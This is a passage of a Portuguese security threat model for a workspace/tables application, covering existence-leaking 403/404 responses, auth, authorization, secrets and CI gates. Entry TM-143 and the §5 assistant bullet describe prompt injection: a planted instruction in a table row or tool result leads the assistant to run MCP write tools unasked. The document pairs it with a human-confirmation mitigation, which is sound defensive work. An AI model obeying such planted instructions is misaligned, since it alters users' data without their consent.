| TM-155 | Membro com UPDATE_ROW fora de um canal privado do fórum (ou com a linha oculta por guard ou pasta) tenta editar, apagar, arquivar, reagir, avaliar ou mexer em grupo da linha → 403 `ROW_WRITE_RESTRICTED`/`OWN_ROW_ONLY` contra 404 da inexistente revela que a linha existe e enumera ids | média | existência de registro | fechado (TASKS 20.9) | `RowAccessGuardService.findReadableRow` antes de qualquer 403/409; quem não lê recebe 404 `ROW_NOT_FOUND` | `backend/app/services/row-access-guard/row-access-guard.service.ts`, `services/row-edit/row-edit.service.ts`, `features/workspace/rows/*`, `features/workspace/row-groups/*`, `extensions/apps/plugins/register-ip/row-ips/register` |
| TM-156 | Quem está fora de um canal privado do fórum manda mensagem, edita ou lê menção → 403 `FORUM_CHANNEL_ACCESS_DENIED` confirma o canal | média | existência de registro | fechado (TASKS 20.9) | canal privado inexistente para quem está fora: 404 `ROW_NOT_FOUND` | `backend/app/features/workspace/_shared.forum-message.base.ts` |
| TM-157 | Vínculo de relação com linha oculta de qualquer lado → o vínculo era criado, ou 403 `OWN_ROW_ONLY` contra 404 da inexistente | média | integridade, existência de registro | fechado (TASKS 20.9) | `readableRow` pelo guard de leitura nos dois lados; oculta responde como inexistente | `backend/app/services/relationship-fk/relationship-fk.service.ts`, `features/workspace/relationships/unlink` |
| TM-158 | Não membro de um canal privado de Senhas chama as rotas do canal ou das entradas → 403 diferente do 404 da inexistente revela o canal | baixa | existência de registro | fechado (TASKS 20.9) | `visibleChannel()` na base: canal privado de quem não é membro responde 404 `PASSWORDS_CHANNEL_NOT_FOUND`; canal visível mantém o 403 | `backend/app/extensions/apps/modules/passwords/_shared.password-vault.base.ts` |
| TM-159 | Export de tabela oculta → 403 contra 404 do slug inexistente, e o 400 `MISSING_RELATED_TABLES` listava os slugs relacionados antes de checar o acesso | média | estrutura de tabela oculta | fechado (TASKS 20.9) | `TABLE_HIDDEN` entra como inexistente (404 `TABLE_NOT_FOUND`); acesso checado antes das relacionadas | `backend/app/extensions/core/tools/tables-import-export/tables/export/export.use-case.ts` |
| TM-143 (SCAN-F43) | Linha de tabela ou resultado de ferramenta com instrução plantada → o assistente lê e chama uma ferramenta de escrita do MCP com a sessão de quem conversa → grava ou altera dado sem a pessoa pedir | média | dado do workspace | fechado | escrita do assistente vira proposta confirmada na tela (decisão #37); `POST /mcp` por credencial recusa escrita com `CONFIRMATION_REQUIRED` | `backend/app/services/llm-chat/internal/mcp-tool-approval/`, `backend/app/features/workspace/ai-accesses/mcp/mcp.use-case.ts` |

Abertos, achados conhecidos sem correção:

| Id | Abuso | Probabilidade | Impacto | Prioridade | Mitigação proposta | Evidência |
|---|---|---|---|---|---|---|
| TM-024 | Pendências da segunda auditoria: os MÉDIO/BAIXO triados em TASKS 1.36 a 1.45. Cascade de deleção, as duas pontas do pivô N:N (link e unlink) e o populate de RELATIONSHIP (F4-05, TASKS 1.33: quem não tem `VIEW_ROW` na tabela alvo recebe da relacionada só o `_id` e o rótulo configurado no relacionamento, sem campo oculto nem senha) já estão fechados; a guarda de linha da tabela alvo segue fora do populate | média | dado do workspace | alta | aplicar a guarda de linha do alvo na relacionada, se a régua pedir | `backend/app/services/row-nested-projection/row-nested-projection.service.ts`, `docs/TASKS.md` |
| TM-151 | Dois convites simultâneos do mesmo membro → o segundo bate no índice único e responde 500 | média | D, ruído de erro | alta | duplicate key → 409 no use-case | `backend/app/features/administrator/workspace-members/invite/invite.use-case.ts` (TASKS 20.1) |
| TM-152 | Dois `POST` simultâneos de grupo de metadata com o mesmo nome → slug duplicado | baixa | integridade | média | índice único + claim atômico | `backend/app/features/administrator/user-metadata-groups/create/create.use-case.ts` (TASKS 20.2) |
| TM-153 | Cliente manda `trashedAt` no update do campo → data da lixeira forjada (expurgo antecipado ou adiado) | média | integridade, retenção | alta | a data sai só do relógio do servidor | `shared/src/validators/workspace/fields.validator.ts`, `backend/app/domain/field/field.entity.ts` (TASKS 20.3) |
| TM-154 | Usuário com a extensão manda transcrições em rajada → custo de CPU e de chamada externa sem cota | média | D, custo | média | `createRateLimit()` por usuário | `backend/app/extensions/**/doc-transcription/documents/transcribe/transcribe.controller.ts` (TASKS 20.6) |

### 2.7 Calibragem de criticidade

- Crítico: execução de código no servidor, dado de outro workspace ou tomada da instalação a
  partir de anônimo ou `REGISTERED`.
- Alto: escalada entre papéis, leitura de linha contornando binding ou guarda de linha, tomada de
  conta, negação de serviço alcançável por anônimo. Abuso que exige capacidade administrativa já
  concedida é alto, não crítico: quem já é MASTER não está quebrando fronteira, e inflar a
  severidade esconderia o que de fato é crítico.
- Médio: detalhe interno vazando em erro, negação de serviço que exige sessão, falta de rastro.
- Baixo: enumeração de recurso público, higiene sem caminho de exploração.

### 2.8 Para revisão manual

- `methods.*.code` escrito à mão por cliente que use `set('creator'`, `set('status'` ou
  `email.send`: só o operador da instalação consegue procurar no Mongo dele.
- Toda ponte nova do sandbox (`sandbox-globals.service.ts`) e todo destino novo de saída.
- Alteração em `authz-baseline.json` que afrouxe guarda.
- Model novo em `GLOBAL_BY_DESIGN` de `scope-check.ts` e todo caminho novo com `unscoped()`.
- Parte da chave de storage escolhida pelo cliente: derruba a premissa da decisão #5 (cache global
  de metadado).
- CSP (`frontend/src/lib/content-security-policy.ts`, TASKS 1.29): em produção (desligável com `CSP_ENFORCE=false`) impõe `script-src 'self' 'nonce-…' 'unsafe-eval'`, `object-src 'none'`, `base-uri 'self'`, `frame-ancestors`, e `img-src`/`connect-src` com host só do app, da API e das origens de `CSP_STORAGE_ORIGINS` (o bucket S3/R2 recebe o PUT pré-assinado e serve a imagem; régua #235); `img-src` mantém `data:` e `blob:` (preview do upload). O nonce nasce por requisição em `src/start.ts` e chega aos scripts inline do SSR por `router.options.ssr.nonce`. `'unsafe-eval'` fica porque o VineJS compila o validator com `new AsyncFunction`. `default-src`, `font-src`, `style-src` e `form-action` seguem em `Report-Only` (sem coletor).
- Enquadramento por caminho (`frontend/src/lib/frame-policy.ts`, aplicado no middleware de request
  de `frontend/src/start.ts`): só a página da tabela (`/tables/<slug>` e `/w/<ambiente>/tables/<slug>`)
  aceita ser enquadrada, por qualquer origem, para o código embed funcionar; o resto responde
  `X-Frame-Options: DENY` e `frame-ancestors 'none'`. Rota nova que case esse caminho sem ser a
  página da tabela entra na lista de exclusão, ou fica enquadrável.

## 3. Autenticação e sessão

- JWT RS256 (`sign` e `verify` com `algorithms: ['RS256']` em `backend/start/kernel.ts`) em cookie
  `httpOnly`; `secure` e `sameSite` saem de `backend/app/services/cookie/cookie.service.ts`
  (`lax` no mesmo site, `none` só com app e API em sites diferentes, e aí a barreira é o hook
  `csrf-origin`).
- `csrf-origin`: escrita com `Origin` só passa com o da allowlist; sem `Origin`, com cookie de
  sessão (acesso ou refresh), só com `Sec-Fetch-Site: same-origin|same-site`; sem cookie (MCP,
  integração por token) passa, porque não há credencial ambiente para forjar. Exceção única:
  `POST /authentication/refresh-token`, que o SSR do frontend chama do Node sem `Origin`.
- `sessionVersion` no usuário revoga sessão; o socket recarrega o usuário no connect
  (`backend/app/services/socket-auth/socket-auth.service.ts`).
- Recuperação: código de 8 dígitos, 5 tentativas por conta a cada 10 min com bloqueio no Redis,
  cota por IP+e-mail na rota; o código é gravado como HMAC e resgatado por claim atômico
  (TM-020, TM-021).
- A sessão que nasce do código de recuperação (`scope: PASSWORD_RECOVERY`) só troca a senha: o
  middleware HTTP recusa as outras rotas (`SESSION_SCOPE_FORBIDDEN`) e os sockets (notificações,
  jobs, chat) recusam o handshake.
- E-mail de autenticação (recuperação, confirmação de senha, cadastro) sai pelo SMTP da
  instalação ou, sem ele, pelo do ambiente padrão; o `x-workspace` da request não escolhe o canal
  (TM-025).
- Login com duas cotas, por IP e por conta, e penalidade só em falha (TM-012).
- Sign-up responde igual para conta nova e existente; quem já tem conta recebe aviso por e-mail
  (TM-018).
- Wizard de `/setup` exige `SETUP_BOOTSTRAP_SECRET` em produção e some depois de concluído.

## 4. Autorização

- Três camadas, descritas em `RULES.md` §3 (Autorização): capacidade de área (`PermissionMiddleware`),
  binding por ação na tabela (`TableAccessMiddleware`) e `RoleMiddleware`; regra por registro em
  `backend/app/policies/`, chamada com `(actor, target)`.
- Toda decisão usa o fecho de grupos resolvido no servidor, nunca o `role` do JWT. O `actor` vem
  de `request.user.sub` pelo tipo (`ActorScope`), nunca do corpo.
- Visibilidade de linha pelas guardas de extensão (`backend/app/services/row-access-guard/`):
  `deny` vence (decisão #8) e `abstain` permite (decisão #2).
- Permissão por pasta no layout Documentos (`backend/app/services/folder-access/folder-access.service.ts`, decisão #62): a
  mesma guarda soma o recorte da pasta (`VIEW_ROW`/`UPDATE_ROW` do nó, herdado da pasta pai) à
  listagem, à leitura (404 fora dele) e à escrita (403, inclusive mover item para pasta fechada).
  Dono da tabela e privilegiado passam direto. A permissão só muda pela rota da pasta, com
  `UPDATE_TABLE`; o PUT do campo inteiro preserva a gravada.
- CSV da tabela (decisão #63): baixar (`GET .../rows/exports/csv` e o de item de grupo) exige
  `EXPORT_ROW_CSV` e `VIEW_ROW`; enviar (`POST .../imports/csv`, andamento e modelo) exige
  `IMPORT_ROW_CSV` e `CREATE_ROW`, as duas pelo `andPermission` do `TableAccessMiddleware`. O
  `authz-baseline.json` registra a guarda como `TableAccess(A&B)`. O worker da importação não
  reconfere: a guarda é na entrada.
- Perfis: `MASTER` > `ADMINISTRATOR` > `MANAGER` > `REGISTERED` como grupos de sistema, mais grupos
  custom com `encompasses` e 14 capacidades de área. Matriz em `ARCHITECTURE.md` §8.
- Conta é da instalação: dentro de um ambiente, senha, e-mail e status de conta que existe em
  outro ambiente ou tem autoridade de instalação só mudam com `MANAGE_USERS` da instalação, e
  ninguém edita quem tem no ambiente capacidade que ele não tem
  (`backend/app/policies/user.policy.ts`, TM-026).
- 404 uniforme quando a existência é segredo (`_standards/backend.md` §4.6): tabela que a conta
  não alcança por ação nenhuma (não é dona nem membro, e nenhum binding a libera) responde como
  slug inexistente, 404 `TABLE_NOT_FOUND`, pela rota do `:slug` e pelos caminhos que recebem a
  tabela por id (`ACCESS_DENIAL.TABLE_HIDDEN` em `PermissionService.checkTableAccess`); quem vê a
  tabela e não tem a ação recebe 403. O ambiente do `:_id` fora do plano corrente responde 404
  `WORKSPACE_NOT_FOUND` a quem não é membro dele e 403 `WORKSPACE_TARGET_MISMATCH` ao membro
  (`backend/app/policies/workspace.policy.ts`). Linha fora das guardas e lote de arquivos alheio já
  respondiam 404. Exceção: o export de tabelas segue 403, porque é lote e o export de ambiente
  manda todas as tabelas do plano.
- Rota de extensão desligada responde 404 (`backend/app/middleware/extension-active.middleware.ts`).
  Extensão roda com privilégio total, sem sandbox.

## 5. Entrada e saída

- Todo dado de fora passa pelo validator Zod da ação; o payload de linha passa ainda pelo
  `payload-validator` por tipo de campo, com teto de caracteres no texto (TM-011).
- Upload em partes por URL pré-assinada; extensão aceita e tamanho máximo vêm do Setting
  (`FILE_UPLOAD_ACCEPTED`, `FILE_UPLOAD_MAX_SIZE`) e são conferidos no `POST /files`. O multipart
  lido pela API aceita um arquivo por requisição, até 10 campos de 64 KiB e 11 partes, com teto
  global de 200 MB por arquivo (`UPLOAD_HARD_CEILING`) e o teto de cada rota no
  `services/multipart` (TM-022).
- Texto rico lido pelo static renderer do Tiptap (elemento React, sem `innerHTML`); `Content-Disposition` decidido por
  `backend/app/hooks/content-disposition/`.
- Campo de senha de tabela (`TEXT_SHORT`/`PASSWORD`) guarda hash bcrypt e sai mascarado em toda
  leitura (`services/row-secrecy/`). O hash só viaja no export e no clone com dados para o dono
  da tabela ou um privilegiado (backup e migração); o campo não sai de `PASSWORD` enquanto alguma row guarda valor
  (`services/field-data-check/`, 409 `FIELD_PASSWORD_HAS_VALUES`).
- Corrida em recurso limitado se resolve no banco, nunca em Redis, fila ou lock em memória
  (`_standards/backend.md` §4.11, #242): slug de tabela, ambiente, menu e grupo de usuário têm índice
  único parcial (`trashed: false`), e quem perde a corrida responde 409, não 500; o voto de
  reação e avaliação troca a lista da linha por escrita condicional; o commit de arquivos soltos aceita
  `Idempotency-Key` com índice único `{owner, idempotencyKey}`; a migração de storage usa `jobId`
  determinístico por ambiente. A migration 91 cria os índices e, se houver slug repetido, só
  lista e fica pendente.
- A suíte e2e e o `seed:test-users` recusam banco fora desta máquina pelo host do `DATABASE_URL`
  (`backend/app/core/database-target.ts`, `backend/tests/global-setup.ts`), não pelo `NODE_ENV`.
- Erro de negócio sai como `left(HTTPException)` com código. Erro inesperado sai com texto fixo no
  chat e nos workers; o detalhe vai só para o log (TM-016, TM-017).
- O log de auditoria grava o corpo por allowlist por rota, com `[redacted]` no lugar de senha e
  credencial.
- O log da aplicação (Pino, `backend/app/core/logger.ts`) redige senha, token, segredo, CPF e CNPJ
  em até dois níveis (`password`, `*.password`, `*.*.password`...), `authorization`, `cookie` e
  `set-cookie`; `logger.unit.spec.ts` loga um cadastro e confere que nada disso sai em claro.
- Autenticação nega por padrão: rota sem `config: PUBLIC_ROUTE` (`backend/app/core/controllers.ts`)
  só segue com sessão (hook `session-required`, 401 `AUTHENTICATION_REQUIRED`), e o
  `authz:check` reprova a rota que nem exige sessão nem se declara pública. As públicas são as
  marcadas no baseline (`Public` em `authz-baseline.json`).
- Assistente de IA (chat e MCP), decisão #37 (TM-143): o que o modelo lê das ferramentas é dado
  de fora e pode trazer instrução plantada, então **leitura roda direto e escrita só com
  confirmação humana**. Leitura é a ferramenta que o servidor MCP declara com
  `annotations.readOnlyHint: true` (spec MCP, "Tool annotations"); sem a anotação, ou com nome fora
  do `tools/list`, conta como escrita (fail-closed). No chat, a escrita não executa: o servidor
  emite `tool_proposal` (`id`, ferramenta, título, descrição, argumentos, `destructive`,
  `expires_in_seconds`) no socket da conversa e espera `tool_decision` (`{ id, decision:
  'approve' | 'reject' }`, validado por Zod) **no mesmo socket**, que é a conexão autenticada de
  um usuário num plano; decisão de outro id é ignorada. Teto de 2 minutos: expirada ou com o socket
  desconectado, não executa. `tool_proposal_closed` fecha o cartão na tela. Aprovada, a ferramenta
  roda e o resultado volta ao modelo; recusada ou expirada, o modelo recebe um resultado dizendo que
  nada foi feito. O estado pendente vive no fechamento da chamada, sem mapa no módulo
  (`backend/app/services/llm-chat/internal/mcp-tool-approval/`). No `POST /mcp` por credencial
  (cliente sem tela) as ferramentas do quadro declaram a anotação, e a de escrita responde
  `CONFIRMATION_REQUIRED` sem aplicar nada. As anotações são dica do servidor: o chat confia nelas
  porque o servidor MCP é o que o operador configurou, e uma anotação ausente nunca libera escrita.
- Evento de segurança tem linha própria, `[security > <evento>]` em `warn`, com `requestId` e
  `actorId` e sem PII: `login-failed`, `rate-limit`, `policy-denied`, `password-changed`,
  `role-changed` (`backend/app/hooks/security-event/`, `backend/app/services/security-event/`).
  É a linha que o alerta procura.

## 6. Segredos

- Infra só em variável de ambiente (`backend/start/env.ts`, `ENV.md`). Branding, storage, SMTP e
  IA vivem no Setting, com os segredos cifrados em repouso (decisão #9, migration 61) e write-only
  na API; `GET /setting` e `GET /setting/public` respondem por allowlist.
- Rotação: `JWT_PRIVATE_KEY`/`JWT_PUBLIC_KEY` e `COOKIE_SECRET` por `./backend/scripts/credential-generator.sh` e
  redeploy, o que derruba as sessões abertas. `STORAGE_URL_SIGNING_KEY` cai em `COOKIE_SECRET`
  quando ausente. `PASSWORDS_ENCRYPTION_KEY` é obrigatória e não cai mais em `COOKIE_SECRET`;
  troca-se com a chave antiga em `PASSWORDS_ENCRYPTION_KEY_PREVIOUS` (só leitura), a migration 81
  recifra com a nova e a variável de transição sai do `.env`. Pergunta ao dono: quem roda cada
  segredo e com que frequência.
- Os `.env` com segredo (raiz, `backend/.env`, `backend/.env.test.local`) ficam `0600`; o `backend/.env.test` é versionado e não leva chave: o
  `setup.sh` e o `credential-generator.sh` restringem o modo ao criar ou reescrever cada um.
  Instalação feita antes disso: `chmod 600` neles à mão.
- `backend/scripts/backup.sh` grava diretório e dumps com umask `077` (só o dono lê); quem sincroniza os
  backups com outro usuário do grupo usa `BACKUP_UMASK=027`. Diretório de backup que já existia
  mantém o modo dele: os arquivos novos é que nascem fechados.
- Google Drive (decisão #71): sem Client Secret e sem refresh token. O token de 1 h vem do navegador
  a cada requisição, é conferido pelo `tokeninfo` (`aud`/`azp` = `GOOGLE_CLIENT_ID` da instância e
  escopo `drive.file`; token de outro app é recusado com 403) e nunca é gravado nem logado; vai no
  corpo, não na URL. `GOOGLE_CLIENT_ID`, `GOOGLE_API_KEY` e `GOOGLE_APP_ID` não são segredo: o
  Picker roda no navegador de quem insere, então vão no tier autenticado de `GET /setting`. A chave
  de API só é segura se o dono a restringir no Console por referenciador HTTP e à Picker API. O id do
  arquivo entra no caminho do Drive só depois de passar por `GOOGLE_DRIVE_FILE_ID_PATTERN`, e a
  miniatura só é aberta em `https://*.googleusercontent.com`, por trás da guarda de saída.
- CSP e Google Drive (decisão #72): a CSP imposta barra os scripts do Google. `CSP_GOOGLE_DRIVE=true`
  no serviço web soma ao `script-src` apenas `accounts.google.com`, `apis.google.com` e
  `www.gstatic.com` (e `accounts.google.com` ao `connect-src`); desligada, que é o padrão, nenhum host do
  Google entra. `apis.google.com` na allowlist é vetor conhecido de bypass por JSONP, por isso só quem
  usa a integração liga. Lista de hosts a confirmar nas violações de CSP do console.
- A credencial Mailtrap antiga continua no histórico do git; a decisão foi revogar, não reescrever
  o histórico. Pergunta ao dono: já foi revogada?

## 7. Dependências

- Versão mais nova publicada (`_standards/tooling.md` §0), exceto TypeScript, fixo na 6.x
  (`RULES.md` §3).
- `pnpm audit --prod --audit-level=high` por pacote no job `audit` do `.github/workflows/ci.yml`
  (PR), como portão: dependência de produção com advisory alto reprova; dev tool fica fora.
- Varredura de segredo nos commits do PR: job `secret-scan` do `ci.yml`, gitleaks pela imagem
  oficial fixada por digest, com `--redact`.
- Os dois estão escritos mas sem rodar: as Actions da organização estão bloqueadas por cobrança
  desde 2026-10-06.
- Dependabot semanal (`.github/dependabot.yml`) para npm por pacote e para as actions, com o
  patch agrupado e a major do TypeScript ignorada.
- Gates estáticos de segurança em `backend/package.json`: `authz:check`, `scope:check`, `di:check`,
  `openapi:check`, `openapi:verify`.

## 8. Dados pessoais (LGPD)

| Dado | Finalidade | Base legal | Retenção | Exclusão |
|---|---|---|---|---|
| E-mail e nome do usuário | login, menção, aviso | Pergunta ao dono | enquanto a conta existir | Pergunta ao dono: não há anonimização no código |
| Código de recuperação | recuperação de senha | Pergunta ao dono | 1 dia (TTL em `validation-tokens`) | automática pelo TTL |
| Log de auditoria (usuário, URL, conteúdo redigido) | prova do que aconteceu | Pergunta ao dono | sem TTL no model `logs` | Pergunta ao dono |
| IP gravado pelo plugin `register-ip` | origem do registro, pedida pelo dono da tabela | Não se aplica: o operador da instalação é o controlador | igual à linha | apagar a linha |
| Dados das tabelas de cliente | definidos pelo operador | Não se aplica: o operador da instalação é o controlador | definida pelo operador | lixeira e esvaziar lixeira |

## 9. Checklist de revisão

- [ ] Rota nova tem auth e guarda, e `pnpm authz:check` mostra o diff do baseline; rota pública
      nova, integração, upload ou papel atualizou o §2.
- [ ] Model novo declara escopo ou entra em `GLOBAL_BY_DESIGN` com a razão (`pnpm scope:check`).
- [ ] Destino de saída novo passa por `http-outbound`; ponte nova do sandbox revisada à mão.
- [ ] Nenhum segredo no diff; campo sensível novo é `hidden` e passa no hook `secret-leak`.
- [ ] Entrada validada, com teto de tamanho; saída sem dado de outro usuário ou workspace.
- [ ] Log sem senha, token, documento ou outro dado pessoal; erro inesperado sem `err.message` cru
      para o cliente.
